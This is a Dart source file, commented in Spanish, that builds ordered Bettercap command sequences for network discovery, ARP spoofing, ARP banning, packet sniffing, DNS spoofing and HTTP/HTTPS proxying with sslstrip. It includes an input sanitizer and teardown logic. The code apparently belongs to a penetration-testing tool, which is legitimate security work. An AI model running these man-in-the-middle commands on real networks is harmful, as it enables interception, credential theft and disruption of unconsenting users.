import 'bettercap_parameters.dart';
import 'bettercap_plan.dart';
import 'bettercap_technique.dart';

/// Construye y sanea los comandos enviados al motor Bettercap.
///
/// El orden es el del Anexo A: setup (`net.recon`, `net.probe`), técnicas en
/// orden arp → sniff → dns → http → https y parada inversa. Todas las cadenas
/// generadas cumplen `isValidCommand`.
final class BettercapCommandBuilder {
  const BettercapCommandBuilder(this.plan);

  final BettercapPlan plan;

  /// Directorio de capturas y exportaciones.
  static const String captureDir = '/var/log/dry_devil/bettercap';

  /// Comandos exactos de arranque, para la vista de revisión.
  List<String> get startCommands => buildStart(plan);

  /// Comandos exactos de parada, para la vista de revisión.
  List<String> get stopCommands => buildStop(plan);

  static final RegExp _pattern = RegExp(r'^[a-z][a-z0-9.]*(?: [ -~]{0,200})?$');

  /// Sanea un comando. Devuelve `null` si no es seguro enviarlo.
  ///
  /// Rechaza explícitamente `;`, `\n` y `\r` aunque el rango imprimible del
  /// regex los admitiría.
  static String? sanitize(String command) {
    if (command.contains(';') ||
        command.contains('\n') ||
        command.contains('\r')) {
      return null;
    }
    final trimmed = command.trim();
    if (trimmed.isEmpty) return null;
    return _pattern.hasMatch(trimmed) ? trimmed : null;
  }

  /// Indica si el comando cumple el patrón y no contiene separadores.
  static bool isValidCommand(String command) => sanitize(command) != null;

  /// Setup implícito: `net.recon on` + `net.probe on`.
  static List<String> buildDiscovery() => const [
    'net.recon on',
    'net.probe on',
  ];

  /// Fin de un descubrimiento: solo apaga el probe, deja el recon pasivo.
  static List<String> buildDiscoveryStop() => const ['net.probe off'];

  /// Sondas opcionales que amplían el descubrimiento de `net.probe`.
  ///
  /// Son best-effort: los nombres corresponden a Bettercap ≥2.30, pero una
  /// versión sin la opción no debe hacer fallar el descubrimiento. El motor
  /// las envía ignorando cualquier error.
  static List<String> discoveryTuning() => const [
    'set net.probe.mdns true',
    'set net.probe.nbns true',
    'set net.probe.upnp true',
    'set net.probe.wsd true',
  ];

  /// Objetivos como variable de entorno (`targets`) para caplets.
  ///
  /// Es el comando explícito pedido al iniciar el run, pero no sustituye a
  /// `arp.spoof.targets`, que sigue siendo el parámetro efectivo de las
  /// acciones ARP. Sin objetivos no se emite nada.
  static List<String> buildTargets(BettercapPlan plan) {
    final ips = plan.targetIps;
    if (ips.isEmpty) return const [];
    return ['set targets $ips'];
  }

  /// Arranque completo de un plan.
  static List<String> buildStart(BettercapPlan plan) {
    return [
      ...buildTargets(plan),
      ...buildDiscovery(),
      if (plan.hasTechnique(BettercapTechnique.arpSpoof))
        ...buildArpCommands(plan),
      if (plan.hasTechnique(BettercapTechnique.arpBan))
        ...buildArpBanCommands(plan),
      if (plan.hasTechnique(BettercapTechnique.netSniff))
        ...buildSniffCommands(plan),
      if (plan.hasTechnique(BettercapTechnique.dnsSpoof))
        ...buildDnsCommands(plan),
      if (plan.hasTechnique(BettercapTechnique.httpProxy))
        ...buildHttpProxyCommands(plan),
      if (plan.hasTechnique(BettercapTechnique.httpsProxy))
        ...buildHttpsProxyCommands(plan),
    ];
  }

  /// Parada de los módulos intentados, en orden inverso.
  ///
  /// `arp.spoof off` va antes de probe/recon para restaurar ARP; el setup
  /// siempre se apaga al final porque siempre se intentó.
  static List<String> buildStop(BettercapPlan plan) {
    return [
      if (plan.hasTechnique(BettercapTechnique.httpsProxy)) 'https.proxy off',
      if (plan.hasTechnique(BettercapTechnique.httpProxy)) 'http.proxy off',
      if (plan.hasTechnique(BettercapTechnique.dnsSpoof)) 'dns.spoof off',
      if (plan.hasTechnique(BettercapTechnique.netSniff)) 'net.sniff off',
      if (plan.hasTechnique(BettercapTechnique.arpSpoof))
        'arp.spoof off'
      else if (plan.hasTechnique(BettercapTechnique.arpBan))
        'arp.ban off',
      'net.probe off',
      'net.recon off',
    ];
  }

  /// Comandos de una técnica concreta (sin setup).
  static List<String> buildTechniqueCommands(
    BettercapPlan plan,
    BettercapTechnique technique,
  ) {
    return switch (technique) {
      BettercapTechnique.arpSpoof => buildArpCommands(plan),
      BettercapTechnique.arpBan => buildArpBanCommands(plan),
      BettercapTechnique.netSniff => buildSniffCommands(plan),
      BettercapTechnique.dnsSpoof => buildDnsCommands(plan),
      BettercapTechnique.httpProxy => buildHttpProxyCommands(plan),
      BettercapTechnique.httpsProxy => buildHttpsProxyCommands(plan),
    };
  }

  /// `arp.spoof`: targets ordenados, forwarding y restauración segura.
  static List<String> buildArpCommands(BettercapPlan plan) {
    final arp = plan.arp;
    return [
      'set arp.spoof.targets ${plan.targetIps}',
      'set arp.spoof.internal ${arp.internal}',
      'set arp.spoof.fullduplex ${arp.fullDuplex}',
      'set arp.spoof.forwarding true',
      'set arp.spoof.skip_restore false',
      if (arp.excludeDevice && plan.interfaceIpv4 != null)
        'set arp.spoof.whitelist ${plan.interfaceIpv4}',
      if (arp.intervalMs != null) 'set arp.spoof.interval ${arp.intervalMs}',
      'arp.spoof on',
    ];
  }

  /// `arp.ban`: como `arp.spoof` pero sin forwarding ni full duplex.
  ///
  /// `arp.ban` es un handler de `arp.spoof`; los targets efectivos siguen
  /// siendo `arp.spoof.targets`. `skip_restore` no está en el modelo y se
  /// mantiene en `false` para restaurar las tablas ARP al parar.
  static List<String> buildArpBanCommands(BettercapPlan plan) {
    final arp = plan.arp;
    return [
      'set arp.spoof.targets ${plan.targetIps}',
      'set arp.spoof.internal ${arp.internal}',
      'set arp.spoof.fullduplex false',
      'set arp.spoof.forwarding false',
      'set arp.spoof.skip_restore false',
      if (arp.excludeDevice && plan.interfaceIpv4 != null)
        'set arp.spoof.whitelist ${plan.interfaceIpv4}',
      if (arp.intervalMs != null) 'set arp.spoof.interval ${arp.intervalMs}',
      'arp.ban on',
    ];
  }

  /// `net.sniff`, con filtro opcional y captura ligada al run.
  static List<String> buildSniffCommands(BettercapPlan plan) {
    final sniff = plan.sniff;
    final filter = sniff.filter.trim();
    final light = sniff.lightCapture;
    final effectiveFilter = filter.isNotEmpty
        ? filter
        : light
        ? 'not arp'
        : '';
    return [
      'set net.sniff.verbose ${light ? false : sniff.verbose}',
      'set net.sniff.local ${sniff.local}',
      if (effectiveFilter.isNotEmpty) 'set net.sniff.filter $effectiveFilter',
      if (sniff.savePcap && !light)
        'set net.sniff.output $captureDir/capture-${plan.id}.pcap',
      'net.sniff on',
    ];
  }

  /// `dns.spoof`: dominios en orden fijo y dirección resuelta por el plan.
  static List<String> buildDnsCommands(BettercapPlan plan) {
    final dns = plan.dns;
    final domains = DnsDomainPresets.ordered(dns.domains).join(',');
    final address = dnsAddress(plan);
    return [
      'set dns.spoof.domains $domains',
      if (address != null) 'set dns.spoof.address $address',
      'set dns.spoof.all ${dns.all}',
      'set dns.spoof.ttl ${dns.ttl}',
      'dns.spoof on',
    ];
  }

  /// Dirección IPv4 de `dns.spoof.address` según [AddressMode].
  static String? dnsAddress(BettercapPlan plan) {
    return switch (plan.dns.addressMode) {
      AddressMode.iface => plan.interfaceIpv4,
      AddressMode.gateway => plan.gatewayIpv4,
      AddressMode.target =>
        plan.targets.isEmpty ? null : plan.targets.first.ipv4,
    };
  }

  /// `http.proxy`.
  static List<String> buildHttpProxyCommands(BettercapPlan plan) {
    final proxy = plan.http;
    return [
      'set http.proxy.port ${proxy.port}',
      'set http.proxy.redirect ${proxy.redirect}',
      'set http.proxy.sslstrip ${proxy.sslstrip}',
      'http.proxy on',
    ];
  }

  /// `https.proxy`.
  static List<String> buildHttpsProxyCommands(BettercapPlan plan) {
    final proxy = plan.https;
    return [
      'set https.proxy.port ${proxy.port}',
      'set https.proxy.redirect ${proxy.redirect}',
      'set https.proxy.sslstrip ${proxy.sslstrip}',
      'https.proxy on',
    ];
  }
}
